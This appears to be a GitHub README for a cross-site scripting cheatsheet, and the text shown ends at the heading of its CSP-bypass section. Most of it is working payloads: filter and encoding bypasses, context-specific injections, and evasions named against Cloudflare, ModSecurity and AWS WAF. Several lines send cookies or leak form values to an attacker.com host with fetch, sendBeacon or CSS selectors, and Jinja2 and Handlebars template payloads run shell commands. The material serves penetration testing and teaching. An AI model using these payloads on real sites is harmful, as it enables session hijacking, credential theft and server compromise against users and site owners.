<div align="center">

# ⚡ XSS Cheatsheet — Cross-Site Scripting Reference

[![Stars](https://img.shields.io/github/stars/ardakocadoruu/xss-cheatsheet?style=social)](https://github.com/ardakocadoruu/xss-cheatsheet)
[![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg)](LICENSE)
[![PRs Welcome](https://img.shields.io/badge/PRs-welcome-brightgreen.svg)](CONTRIBUTING.md)
[![Last Updated](https://img.shields.io/badge/Updated-2026-blue.svg)]()
[![Payloads](https://img.shields.io/badge/Payloads-500%2B-red.svg)]()

**The most comprehensive XSS reference on GitHub.**  
Reflected · Stored · DOM · Blind XSS — payloads, filter bypasses, WAF evasion, CSP bypass, mXSS, prototype pollution chains, and real-world CVEs. Updated for 2026.

[Payloads](#-basic-payloads) · [Filter Bypass](#-filter-bypass) · [WAF Evasion](#-waf-evasion) · [DOM XSS](#-dom-based-xss) · [CSP Bypass](#-csp-bypass) · [Blind XSS](#-blind-xss) · [Advanced](#-advanced-techniques) · [Tools](#-tools)

</div>

---

## Table of Contents

- [What is XSS?](#-what-is-xss)
- [XSS Types](#-xss-types)
- [Basic Payloads](#-basic-payloads)
  - [Classic Payloads](#classic)
  - [Alert Alternatives](#alert-alternatives-when-alert-is-blocked)
  - [Without Parentheses](#without-parentheses)
  - [Without Spaces](#without-spaces)
  - [With Quotes Stripped](#with-quotes-stripped)
- [Filter Bypass](#-filter-bypass)
  - [Case Variation](#case-variation)
  - [Tag Obfuscation](#tag-obfuscation)
  - [Event Handler List](#event-handler-list)
  - [HTML Encoding](#html-encoding)
  - [JavaScript Encoding](#javascript-encoding)
  - [URL Encoding](#url-encoding)
  - [Double Encoding](#double-encoding)
  - [SVG Payloads](#svg-payloads)
  - [HTML5 Specific](#html5-specific)
  - [Data URI](#data-uri)
- [Context-Specific Payloads](#-context-specific-payloads)
  - [HTML Context](#html-context)
  - [HTML Attribute Context](#html-attribute-context)
  - [JavaScript Context](#javascript-context)
  - [JavaScript String Context](#javascript-string-context)
  - [URL Context](#url-context-hrefsrc-attributes)
  - [CSS Context](#css-context)
  - [JSON / Template Context](#jsontemplate-context)
- [WAF Evasion](#-waf-evasion)
  - [Cloudflare Bypass](#cloudflare-bypass)
  - [ModSecurity Bypass](#modsecurity-bypass)
  - [AWS WAF Bypass](#aws-waf-bypass)
  - [Generic Evasion](#generic-waf-evasion)
- [CSP Bypass](#-csp-bypass)
  - [unsafe-inline](#unsafe-inline-present)
  - [script-src self](#script-src-self-only)
  - [CDN Whitelists](#whitelisted-cdn-domains)
  - [base-uri missing](#base-uri-missing)
  - [Dangling Markup](#via-dangling-markup)
  - [Nonce-based CSP](#nonce-based-csp)
- [DOM-Based XSS](#-dom-based-xss)
  - [Common Sources](#common-sources)
  - [Common Sinks](#common-sinks)
  - [DOM XSS Payloads](#dom-xss-payloads)
  - [AngularJS Template Injection](#angularjs-template-injection)
- [Blind XSS](#-blind-xss)
- [XSS Polyglots](#-xss-polyglots)
- [XSS via File Upload](#-xss-via-file-upload)
- [XSS in HTTP Headers](#-xss-in-http-headers)
- [XSS to RCE](#-xss-to-rce)
- [Advanced Techniques](#-advanced-techniques)
  - [mXSS](#mxss-mutation-xss)
  - [DOM Clobbering](#dom-clobbering)
  - [Prototype Pollution to XSS](#prototype-pollution-to-xss)
  - [CSTI](#csti-client-side-template-injection)
- [Defense](#-defense)
- [Real-World CVEs](#-real-world-cves)
- [Tools](#-tools)
- [References](#-references)
- [Contributing](#contributing)

---

## 🎯 What is XSS?

Cross-Site Scripting (XSS) is a client-side code injection attack where an attacker injects malicious scripts into content served by a trusted web application. When a victim's browser renders the page, the injected script executes with the same privileges as legitimate scripts from that origin.

### Why XSS Matters

XSS is consistently in the OWASP Top 10 because the impact is severe and the attack surface is enormous:

| Impact | Description |
|--------|-------------|
| **Session Hijacking** | Steal `document.cookie` and take over authenticated sessions |
| **Account Takeover** | Change email/password via forged requests using the victim's session |
| **Keylogging** | Capture every keystroke, including passwords, credit card numbers |
| **Phishing** | Inject fake login forms that submit credentials to attacker |
| **Defacement** | Modify page content to spread misinformation or embarrass the target |
| **Malware Distribution** | Redirect victims to exploit kits |
| **Crypto Mining** | Run cryptominers in victim browsers |
| **SSRF / Internal Port Scan** | Use victim's browser to probe internal network |
| **Credential Harvesting** | Read autofilled credentials from the DOM |
| **Screenshot / Webcam** | Capture screen via `getDisplayMedia()`, webcam via `getUserMedia()` |

### The Same-Origin Policy and XSS

XSS defeats the Same-Origin Policy (SOP). Because the malicious script is served *from the target origin*, the browser treats it as trusted. This means XSS gives an attacker:

- Full read/write access to the DOM
- Access to all cookies **not** protected by `HttpOnly`
- The ability to make authenticated XHR/fetch requests to the same origin
- Access to `localStorage` and `sessionStorage`

---

## 🗺️ XSS Types

```
Cross-Site Scripting (XSS)
│
├── Reflected XSS
│   ├── Payload in request, reflected in response immediately
│   ├── Requires victim to click crafted link
│   ├── Stored: NO — not persistent
│   └── Example: search?q=<script>alert(1)</script>
│
├── Stored XSS (Persistent)
│   ├── Payload stored in database, file, log, etc.
│   ├── Executes on every page load for every victim
│   ├── Stored: YES — most dangerous type
│   └── Example: comment field, profile name, forum post
│
├── DOM-Based XSS
│   ├── Payload processed by client-side JS, never reaches server
│   ├── Source → Sink flow entirely in browser
│   ├── Often missed by server-side WAFs and scanners
│   └── Example: location.hash → innerHTML assignment
│
└── Blind XSS
    ├── Payload executes in a different context than where it's injected
    ├── Fires in admin panels, log viewers, CRM systems
    ├── Time delay between injection and execution (hours/days)
    └── Example: support ticket field that fires in agent dashboard
```

| Type | Persistence | Who Gets Hit | Server Sees Payload? |
|------|-------------|--------------|----------------------|
| Reflected | No | Targeted victim | Yes |
| Stored | Yes | All visitors | Yes |
| DOM | No | Targeted victim | Usually No |
| Blind | Yes (remote) | Admin / backend user | Yes (at injection point) |

---

## 💥 Basic Payloads

### Classic

The foundational payloads every security researcher knows. These work where no filtering exists.

```html
<!-- Standard script tag -->
<script>alert(1)</script>

<!-- With domain in alert for proof-of-concept -->
<script>alert(document.domain)</script>

<!-- Cookie theft proof-of-concept -->
<script>alert(document.cookie)</script>

<!-- Script with src — load external JS -->
<script src=https://attacker.com/xss.js></script>

<!-- With type attribute -->
<script type="text/javascript">alert(1)</script>

<!-- Newline in script tag -->
<script>
alert(1)
</script>

<!-- Multiple statements -->
<script>var x=1;alert(x)</script>

<!-- Using window.alert -->
<script>window.alert(1)</script>

<!-- With character reference -->
<script>alert&#40;1&#41;</script>

<!-- IIFE (Immediately Invoked Function Expression) -->
<script>(function(){alert(1)})()</script>

<!-- Arrow function -->
<script>(() => alert(1))()</script>
```

### Alert Alternatives (when `alert` is blocked)

Many modern applications and WAFs block the word `alert`. Use these alternatives:

```javascript
// confirm() — shows OK/Cancel dialog
<script>confirm(1)</script>

// prompt() — shows input dialog  
<script>prompt(1)</script>

// console.log() — silent, check browser console
<script>console.log(document.cookie)</script>

// print() — opens print dialog (noisy but visible)
<script>print()</script>

// debugger — pauses DevTools if open
<script>debugger</script>

// throw — visible in console as uncaught error
<script>throw 1</script>

// Using window object
<script>window['alert'](1)</script>

// Using top
<script>top['alert'](1)</script>

// Constructing alert string to evade static analysis
<script>window['\x61\x6c\x65\x72\x74'](1)</script>

// Using eval
<script>eval('ale'+'rt(1)')</script>

// Function constructor
<script>Function('alert(1)')()</script>

// setTimeout / setInterval
<script>setTimeout(alert,0,1)</script>
<script>setInterval(alert,9999,1)</script>

// Using fetch to exfiltrate (when alert is blocked entirely)
<script>fetch('https://attacker.com/?c='+document.cookie)</script>

// navigator.sendBeacon — harder to block, works on page unload
<script>navigator.sendBeacon('https://attacker.com/',document.cookie)</script>
```

### Without Parentheses

Parentheses are sometimes filtered. These techniques execute code without them:

```javascript
// Template literal as argument (backtick replaces parentheses)
<script>alert`1`</script>
<script>alert`${document.cookie}`</script>

// onerror with template literal
<img src=x onerror=alert`1`>

// throw with alert as onerror
<script>window.onerror=alert;throw 1</script>

// Using location
<script>location='javascript:alert\x281\x29'</script>

// Using execCommand (legacy)
<svg><script>alert&#40;1&#41;</script></svg>

// document.write with encoded parens
<script>document.write('\x3cimg src=x onerror=alert`1`\x3e')</script>

// msExecAttr (IE legacy)
// <div id=x tabindex=1 onactivate=alert(1)></div>

// via.href
<a href="javascript:alert`1`">click</a>
```

### Without Spaces

When spaces are stripped or flagged:

```html
<!-- Slash as space alternative -->
<img/src=x/onerror=alert(1)>

<!-- Tab character (0x09) -->
<img	src=x	onerror=alert(1)>

<!-- Newline in attribute -->
<img
src=x
onerror=alert(1)>

<!-- Self-closing with no space -->
<svg/onload=alert(1)>

<!-- Double slash -->
<img//src=x//onerror=alert(1)>

<!-- NULL byte as separator (some parsers) -->
<img src=x%00onerror=alert(1)>
```

### With Quotes Stripped

When single and double quotes are removed:

```html
<!-- No quotes needed for simple values -->
<img src=x onerror=alert(1)>

<!-- Backtick as attribute delimiter (IE/old browsers) -->
<img src=`x` onerror=`alert(1)`>

<!-- No quotes on src -->
<script src=//attacker.com/x.js></script>

<!-- HTML entities for quotes inside attributes -->
<img src=x onerror=alert&lpar;1&rpar;>

<!-- javascript: protocol without quotes -->
<a href=javascript:alert(1)>XSS</a>

<!-- Object to string coercion — no quotes needed -->
<img src=x onerror=alert(document.domain)>
```

---

## 🔓 Filter Bypass

### Case Variation

HTML tag names and attribute names are case-insensitive. Mix case to bypass case-sensitive filters:

```html
<ScRiPt>alert(1)</ScRiPt>
<SCRIPT>alert(1)</SCRIPT>
<Script>alert(1)</Script>
<sCrIpT>alert(1)</sCrIpT>

<!-- Event handler case variation -->
<img src=x OnErRoR=alert(1)>
<img src=x ONERROR=alert(1)>
<img src=x oNlOaD=alert(1)>

<!-- SVG case -->
<SVG ONLOAD=alert(1)>
<Svg OnLoad=alert(1)>
```

### Tag Obfuscation

Confuse parsers by breaking tags in ways browsers still understand:

```html
<!-- Nested script tag breaks naive regex -->
<scr<script>ipt>alert(1)</scr</script>ipt>

<!-- HTML comment inside tag (IE) -->
<img src=x onerror=alert(1) <!-- -->

<!-- Unknown attribute (ignored by browser) -->
<script/xss>alert(1)</script>

<!-- Null byte in tag name (some parsers ignore it) -->
<scri\x00pt>alert(1)</scri\x00pt>

<!-- Tab in tag name -->
<scri	pt>alert(1)</scri	pt>

<!-- Newline in tag name -->
<scri
pt>alert(1)</scri
pt>

<!-- Extra < inside tag (some parsers) -->
<<script>alert(1)</script>

<!-- Unclosed tags that still execute -->
<script>alert(1)//

<!-- Fake closing tag -->
</textarea><script>alert(1)</script>
</title><script>alert(1)</script>
</style><script>alert(1)</script>
</noscript><script>alert(1)</script>
```

### Event Handler List

A comprehensive list of HTML event handlers usable for XSS. For the full reference with browser support, see [`payloads/event-handlers.md`](payloads/event-handlers.md).

**Mouse Events:**
```html
<div onmouseover="alert(1)">Hover me</div>
<div onmouseout="alert(1)">Hover then leave</div>
<div onmousedown="alert(1)">Click down</div>
<div onmouseup="alert(1)">Release click</div>
<div onclick="alert(1)">Click me</div>
<div ondblclick="alert(1)">Double click</div>
<div onmousemove="alert(1)">Move mouse</div>
<div oncontextmenu="alert(1)">Right click</div>
<div onwheel="alert(1)">Scroll wheel</div>
```

**Focus Events (no interaction on tabindex elements):**
```html
<input onfocus=alert(1) autofocus>
<input onblur=alert(1) autofocus><input autofocus>
<select onfocus=alert(1) autofocus></select>
<textarea onfocus=alert(1) autofocus></textarea>
<a href=# onfocus=alert(1) id=x tabindex=1>link</a>
```

**Form Events:**
```html
<form onsubmit="alert(1)"><input type=submit></form>
<form><input type=text oninput="alert(1)"></form>
<form><input type=text onchange="alert(1)"></form>
<form onreset="alert(1)"><input type=reset></form>
```

**Load Events (fire without user interaction):**
```html
<body onload=alert(1)>
<img src=x onerror=alert(1)>
<img src=1.jpg onload=alert(1)>
<svg onload=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
<object data=x:x onerror=alert(1)>
<link rel=stylesheet href=x onerror=alert(1)>
<script src=x onerror=alert(1)></script>
<iframe src=x onload=alert(1)></iframe>
```

**HTML5 Events (user interaction):**
```html
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>scrolling</marquee>
<video autoplay onplay=alert(1)><source src=x></video>
<audio autoplay onplay=alert(1)><source src=x></audio>
<input type=range oninput=alert(1)>
<input type=color onchange=alert(1)>
```

**Clipboard Events:**
```html
<input oncopy=alert(1)>
<input oncut=alert(1)>
<input onpaste=alert(1)>
```

**Drag Events:**
```html
<div draggable=true ondragstart=alert(1)>drag me</div>
<div ondragover="alert(1)" ondrop="alert(1)">drop here</div>
```

**Animation/Transition Events:**
```html
<!-- Requires CSS animation defined -->
<style>@keyframes x{}</style>
<div style="animation-name:x" onanimationstart="alert(1)"></div>
<div style="animation-name:x" onanimationend="alert(1)"></div>
<div style="transition:color 1s" ontransitionend="alert(1)" onmouseover="this.style.color='red'">hover</div>
```

**Pointer Events:**
```html
<div onpointerover=alert(1)>hover</div>
<div onpointerenter=alert(1)>hover</div>
<div onpointerdown=alert(1)>press</div>
<div onpointerup=alert(1)>release</div>
```

### HTML Encoding

Encode `<`, `>`, `"`, `'`, `&` using HTML entities. Browsers decode these before parsing attributes:

```html
<!-- Decimal encoding -->
&#60;script&#62;alert(1)&#60;/script&#62;
<!-- = <script>alert(1)</script> -->

<!-- Hex encoding -->
&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;

<!-- Named entities -->
&lt;script&gt;alert(1)&lt;/script&gt;

<!-- Mixed encoding -->
&#x3C;script>alert(1)</script>

<!-- Inside attribute values (decoded before event handler executes) -->
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;">
<!-- = alert(1) -->

<!-- Hex entities in attribute -->
<img src=x onerror="&#x61;&#x6C;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;">

<!-- Zero-padded entities -->
<img src=x onerror="&#0000097lert(1)">

<!-- With semicolon omitted (works in HTML context) -->
<img src=x onerror=&#97lert(1)>
```

### JavaScript Encoding

Inside JavaScript strings and attribute values, unicode escapes are processed:

```javascript
// \uXXXX unicode escapes
<script>'\u0061\u006C\u0065\u0072\u0074\u0028\u0031\u0029'</script>
// But you need eval to execute it:
<script>eval('\u0061\u006C\u0065\u0072\u0074\u0028\u0031\u0029')</script>

// \x hex escapes
<script>eval('\x61\x6c\x65\x72\x74\x28\x31\x29')</script>

// Octal escapes (non-strict mode)
<script>eval('\141\154\145\162\164\50\61\51')</script>

// Template literals with tagged templates
<script>String.raw`\u{61}lert`(1)</script>

// String.fromCharCode
<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>

// Spread into String.fromCharCode
<script>eval(String.fromCharCode(...[97,108,101,114,116,40,49,41]))</script>

// atob (base64 decode)
<script>eval(atob('YWxlcnQoMSk='))</script>

// In URL context — \uXXXX in href
<a href="javascript:\u0061lert(1)">click</a>
<a href="javascript:\u{61}lert(1)">click</a>
```

### URL Encoding

When payload is reflected inside URL parameters or `href`/`src` attributes:

```
%3Cscript%3Ealert(1)%3C/script%3E
= <script>alert(1)</script>

%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E
= <img src=x onerror=alert(1)>

javascript:%61lert(1)
= javascript:alert(1)

javascript:void(alert(1))

// With newline (bypasses some URL filters)
java%0ascript:alert(1)
java%09script:alert(1)
java%0Dscript:alert(1)

// Tab, CR, LF in protocol
&#9;javascript:alert(1)
&#10;javascript:alert(1)
&#13;javascript:alert(1)
```

### Double Encoding

When the application decodes once before filtering, then the browser decodes again:

```
%253Cscript%253E = URL decode once → %3Cscript%3E = URL decode twice → <script>

%253Cscript%253Ealert(1)%253C%252Fscript%253E

// Double-encoded event handler
%2522%2520onmouseover%253Dalert(1)%2520x%253D%2522
= %22 onmouseover%3Dalert(1) x%3D%22
= " onmouseover=alert(1) x="

// Useful when app does urldecode() then inserts into HTML without encoding
```

### SVG Payloads

SVG is an XML-based format that supports script execution and is often allowed where HTML tags are not:

```html
<!-- Basic SVG onload -->
<svg onload=alert(1)>

<!-- SVG with script tag -->
<svg><script>alert(1)</script></svg>

<!-- SVG with script in namespace -->
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(1)</script>
</svg>

<!-- SVG animate -->
<svg><animate onbegin=alert(1) attributeName=x></svg>

<!-- SVG set -->
<svg><set attributeName=x onend=alert(1) dur=1></svg>

<!-- SVG use -->
<svg><use href="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>#x"/></svg>

<!-- SVG image href -->
<svg><image href=1 onerror=alert(1)></svg>

<!-- SVG CDATA -->
<svg><script><![CDATA[alert(1)]]></script></svg>

<!-- SVG in foreignObject -->
<svg><foreignObject><div xmlns="http://www.w3.org/1999/xhtml"><iframe onload=alert(1)></iframe></div></foreignObject></svg>

<!-- Uploaded SVG file payload -->
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">
  <circle cx="50" cy="50" r="40"/>
</svg>
```

### HTML5 Specific

HTML5 introduced new elements and attributes that can be abused:

```html
<!-- details/summary — no click needed when open attribute present -->
<details open ontoggle=alert(1)>

<!-- details without open — requires user click -->
<details ontoggle=alert(1)><summary>click</summary></details>

<!-- video/audio with autoplay -->
<video autoplay onplay=alert(1)><source src=valid.mp4></video>
<audio autoplay onplay=alert(1)><source src=valid.mp3></audio>

<!-- video poster -->
<video poster=javascript:alert(1)//></video>

<!-- marquee (deprecated but still works in many browsers) -->
<marquee onstart=alert(1)>text</marquee>
<marquee loop=1 onfinish=alert(1)>text</marquee>

<!-- input with autofocus — fires without click -->
<input autofocus onfocus=alert(1)>
<input autofocus onblur=alert(1)><input autofocus>

<!-- select with autofocus -->
<select autofocus onfocus=alert(1)></select>

<!-- keygen (deprecated, removed from Chrome) -->
<keygen autofocus onfocus=alert(1)>

<!-- meter -->
<meter onmouseover=alert(1)>1</meter>

<!-- object with data -->
<object data="javascript:alert(1)">

<!-- embed -->
<embed src="javascript:alert(1)">

<!-- form action as javascript: -->
<form action=javascript:alert(1)><input type=submit>

<!-- isindex (ancient, but interesting) -->
<isindex action=javascript:alert(1) type=submit>

<!-- base href -->
<base href=javascript:alert(1);//>

<!-- link with stylesheet that loads attacker CSS -->
<link rel=stylesheet href=//attacker.com/x.css>

<!-- script type tricks (modern parsers still execute) -->
<script type=text/javascript>alert(1)</script>
<script type=application/javascript>alert(1)</script>
<script language=javascript>alert(1)</script>
```

### Data URI

`data:` URIs can contain full HTML documents that execute scripts:

```html
<!-- Basic data URI in iframe -->
<iframe src="data:text/html,<script>alert(document.domain)</script>">

<!-- Base64 encoded -->
<iframe src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">

<!-- In anchor href -->
<a href="data:text/html,<script>alert(1)</script>">click</a>

<!-- data: in object -->
<object data="data:text/html,<script>alert(1)</script>">

<!-- With charset -->
<iframe src="data:text/html;charset=utf-8,<script>alert(1)</script>">

<!-- SVG data URI with script -->
<img src="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' onload='alert(1)'/>">

<!-- Note: data: URIs are blocked by CSP default-src and many are same-origin restricted -->
<!-- They work in href/src of elements in browsers without strict CSP -->
```

---

## 🌐 Context-Specific Payloads

Understanding injection context is the most critical skill in XSS exploitation. The same payload won't work everywhere.

### HTML Context

Injecting between HTML tags. Anything you insert becomes part of the HTML document:

```html
<!-- Direct tag injection -->
You searched for: <script>alert(1)</script>

<!-- Tag injection with event -->
<img src=x onerror=alert(1)>

<!-- Svg injection -->
<svg onload=alert(1)>

<!-- If script is blocked, use events -->
<body onload=alert(1)>

<!-- Use unused tags that don't affect layout -->
<xss onmouseover=alert(1)>hover</xss>

<!-- Custom elements fire events -->
<custom-element onmouseover=alert(1)>

<!-- Without any visible tag change using template -->
<template><script>alert(1)</script></template>

<!-- noscript injection (when JS is disabled in scanner) -->
<noscript><p title="</noscript><script>alert(1)</script>">
```

### HTML Attribute Context

Injecting inside an attribute value. You need to break out of the attribute first:

```html
<!-- Input value: <input value="INJECT"> -->
<!-- Payload: " onmouseover="alert(1)" x=" -->
<input value="" onmouseover="alert(1)" x="">

<!-- Without closing quote — broken attribute -->
<input value=" onmouseover=alert(1) x=">

<!-- Breaking out and adding new tag -->
<input value=""><script>alert(1)</script>

<!-- Single-quoted attribute: <input value='INJECT'> -->
<!-- Payload: ' onmouseover='alert(1) -->
<input value='' onmouseover='alert(1)'>

<!-- Unquoted attribute: <input value=INJECT> -->
<!-- Any whitespace or special char breaks it -->
<input value= onmouseover=alert(1)>

<!-- href attribute — javascript: protocol -->
<a href="javascript:alert(1)">click</a>

<!-- src attribute — javascript: in some tags -->
<img src="javascript:alert(1)"> <!-- blocked in modern browsers -->
<iframe src="javascript:alert(1)"></iframe> <!-- works in some contexts -->

<!-- action attribute -->
<form action="javascript:alert(1)"><input type=submit></form>
```

### JavaScript Context

Injecting inside a `<script>` block or an external `.js` file:

```javascript
// Source: var name = "INJECT";
// Payload: ";alert(1);//
var name = "";alert(1);//";

// Source: var name = 'INJECT';
// Payload: ';alert(1);//
var name = '';alert(1);//';

// Source: var data = INJECT;  (unquoted — JSON-like)
// Payload: 1;alert(1)
var data = 1;alert(1);

// Source: <!-- INJECT -->
// In old XHTML where comments are meaningful
// Payload: --><script>alert(1)</script><!--
<!-- --><script>alert(1)</script><!-- -->

// Closing script tag to break out
// Source: <script>var x = "INJECT"</script>
// Payload: </script><script>alert(1)</script>
<script>var x = "</script><script>alert(1)</script>"</script>

// Template literal context: var x = `INJECT`
// Payload: ${alert(1)}
var x = `${alert(1)}`

// Inside regex context: var re = /INJECT/
// Payload: /;alert(1);//
var re = /;alert(1);///
```

### JavaScript String Context

Breaking out of JavaScript string contexts specifically:

```javascript
// Double-quote string — most common
';alert(1)//
";alert(1)//
\';alert(1)//
\";alert(1)//

// If backslash escaping is applied:
// Input: test\'
// Result: test\\' (escape is escaped, quote ends string)
// Payload: test\
// → test\' — the backslash escapes the quote, payload follows

// String concatenation abuse
'+alert(1)+'
"+alert(1)+"

// Unicode line terminators that break JS strings (U+2028, U+2029)
// These characters act as line terminators in JS, breaking strings
// Payload in URL: test%E2%80%A8alert(1)

// Template literal escape
`${alert(1)}`
`\`;alert(1);//`

// In JSON reflected into script:
// {"name": "INJECT"}
// Payload: ","x":"</script><script>alert(1)</script>
```

### URL Context (href/src attributes)

When your input is placed inside `href`, `src`, `action`, or similar URL attributes:

```
javascript:alert(1)
javascript:alert(document.cookie)
javascript:void(alert(1))
javascript://comment%0Aalert(1)

// Bypass with line terminators (decoded before parsing)
java&#x09;script:alert(1)    <!-- tab -->
java&#x0A;script:alert(1)    <!-- newline -->
java&#x0D;script:alert(1)    <!-- carriage return -->

// Protocol-relative in src/href that you can control domain
//attacker.com/xss.js

// In href with whitespace before protocol (some parsers strip it)
" href="  javascript:alert(1)

// vbscript (IE only, legacy)
vbscript:msgbox(1)
```

### CSS Context

XSS via CSS is mostly historical (IE `expression()`), but still relevant in some contexts:

```css
/* Internet Explorer expression() — executes JavaScript */
<div style="width:expression(alert(1))">

/* Modern CSS doesn't allow JS execution, but can be used for data exfiltration */
/* Attribute selector exfiltration (blind) */
input[value^=a] { background: url(//attacker.com/?c=a) }
input[value^=b] { background: url(//attacker.com/?c=b) }
/* ... repeat for all chars */

/* CSS injection → stylesheet → load attacker CSS */
<link rel=stylesheet href=//attacker.com/x.css>

/* In <style> tag — can use @import */
<style>@import 'https://attacker.com/x.css'</style>

/* -moz-binding (Firefox, ancient) */
<div style="-moz-binding:url(http://attacker.com/xss.xml#xss)">

/* CSS content property with script (HTML parser quirk) */
<style>*{x:expression(alert(1))}</style>
```

### JSON/Template Context

When payload is reflected inside JSON responses or server-side template engines:

```javascript
// JSON reflected in script tag:
// <script>var data = {"user":"INJECT"};</script>
// Payload: "}; alert(1); var x = {"y":"
var data = {"user":""}; alert(1); var x = {"y":""};

// JSON with JSONP callback injection:
// callback=INJECT&data=...
// Payload: alert(1)//
alert(1)//({...})

// AngularJS template injection (double curly braces)
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
{{[].pop.constructor('alert(1)')()}}
{{'a'.constructor.prototype.charAt=[].join;$eval('x=alert(1)')}}

// Vue.js template injection
{{_c.constructor('alert(1)')()}}

// Jinja2/Twig (server-side, but sometimes reflected with no output encoding)
{{7*7}}  — test for SSTI first
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}

// Handlebars
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

---

## 🚫 WAF Evasion

WAF bypass is an art of understanding how WAFs tokenize and match patterns vs. how browsers parse HTML. For the deep-dive guide, see [`payloads/waf-bypass.md`](payloads/waf-bypass.md).

### Cloudflare Bypass

Cloudflare's WAF uses a combination of signature matching and anomaly scoring. Known bypass techniques (as of 2025-2026):

```html
<!-- Unusual tag with event handler (avoids common regex) -->
<xss id=x tabindex=1 onfocus=alert(1) style=display:block autofocus>

<!-- SVG animate — often missed by Cloudflare signatures -->
<svg><animate onbegin=alert(1) attributeName=x dur=1s>

<!-- details/summary bypass -->
<details/open/ontoggle=alert`1`>

<!-- Concatenation in event handler -->
<img src=x onerror="window['ale'+'rt'](1)">

<!-- HTML entity in handler value -->
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>

<!-- Newline inside tag -->
<img src
=x onerror
=alert(1)>

<!-- Using less common event handlers -->
<body onpageshow=alert(1)>

<!-- fromCharCode bypass -->
<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,49,41))>

<!-- Cloudflare often misses these in 2025: -->
<object data="data:text/html,<script>alert(1)</script>">
<iframe srcdoc="<script>alert(1)</script>">
```

### ModSecurity Bypass

ModSecurity CRS (Core Rule Set) uses a paranoia-level system. Default is level 1-2. Bypasses:

```html
<!-- Comment insertion inside tags breaks rule regex -->
<script/*comment*/>alert(1)</script>

<!-- Unusual whitespace between attributes -->
<img	src=x	onerror=alert(1)>

<!-- HTML entities in attribute names (some versions) -->
<img src=x &#111;nerror=alert(1)>

<!-- Attribute value with mixed encoding -->
<img src=x onerror="\u0061\u006c\u0065\u0072\u0074(1)">

<!-- PHP+ModSecurity: Null byte can truncate rule matching -->
<scri%00pt>alert(1)</scri%00pt>

<!-- javascript: with unusual whitespace -->
<a href="javascript&#58;alert(1)">

<!-- Using uncommon tags not in CRS ruleset -->
<xml onreadystatechange=alert(1)>

<!-- Chunked Transfer Encoding: bypasses body inspection on some configs -->
<!-- The request body is split into chunks, each inspected separately -->
<!-- "scri" + "pt>" across chunk boundary bypasses string matching -->

<!-- Long payload to exceed inspection limit (RequestBodyNoFilesLimit) -->
<!-- Prepend 10KB of benign data before the payload -->

<!-- Bypassing CRS via parameter pollution -->
<!-- GET /page?x=<scri&x=pt>alert(1)</scri&x=pt> -->
```

### AWS WAF Bypass

AWS Managed Rules for XSS are signature-based and updated periodically:

```html
<!-- AWS WAF often misses case variations in unusual combos -->
<ScRiPt>alert(1)</ScRiPt>

<!-- Non-standard protocols in href -->
<a href="javASCRIPT:alert(1)">

<!-- SVG-based — often not covered by XSS rule groups -->
<svg><script>alert(1)</script></svg>

<!-- Using iframe with srcdoc -->
<iframe srcdoc="&#x3C;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3E;&#x61;&#x6C;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;&#x3C;&#x2F;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3E;"></iframe>

<!-- AWS WAF size limits — very large requests may not be fully inspected -->
<!-- First 8KB is inspected by default in request body -->
<!-- Prepend 8KB+ of benign data in a request body parameter -->

<!-- Polyglot that avoids keyword detection -->
<img src=`x`onerror=`confirm\`1\``>

<!-- Comment in javascript: protocol -->
<a href="javascript://attacker.com/%0Aalert(1)">XSS</a>
```

### Generic WAF Evasion

Techniques that work against multiple WAF products:

```html
<!-- Comment insertion in JavaScript (inside script blocks) -->
<script>al/*comment*/ert(1)</script>
<script>al//comment\nert(1)</script>

<!-- Unusual whitespace characters (not 0x20 space) -->
<!-- Tab (0x09), Newline (0x0A), CR (0x0D), Form Feed (0x0C), Vertical Tab (0x0B) -->
<img%09src=x%09onerror=alert(1)>
<img%0Asrc=x%0Aonerror=alert(1)>

<!-- HTTP Parameter Pollution -->
?search=<script&search=>alert(1)</script>

<!-- Chunked encoding (HTTP/1.1) -->
Transfer-Encoding: chunked
<!-- Split the malicious payload across chunk boundaries -->

<!-- Unicode normalization abuse -->
<!-- Some WAFs normalize unicode before matching, some don't -->
<!-- ＜script＞ (fullwidth chars) → browsers may render as <script> -->
＜script＞alert(1)＜/script＞

<!-- Character encoding mismatch -->
<!-- If WAF and app use different charset detection -->
<!-- Inject BOM + non-UTF8 encoded payload -->

<!-- Very large Content-Type or Accept header -->
<!-- Some WAFs skip inspection after header size threshold -->

<!-- Multiple Content-Type headers (HTTP smuggling-adjacent) -->
Content-Type: text/plain
Content-Type: text/html

<!-- Content-Encoding: identity (avoids decompression in some WAFs) -->

<!-- Null character in various positions -->
<scri%00pt>alert(1)</scri%00pt>
<img src=x%00onerror=alert(1)>

<!-- Injecting in rarely-inspected parameters -->
<!-- Cookie values, X-Forwarded-For, Referer — often not WAF-inspected -->
Cookie: tracking=<script>alert(1)</script>
```

---

## 🔒 CSP Bypass

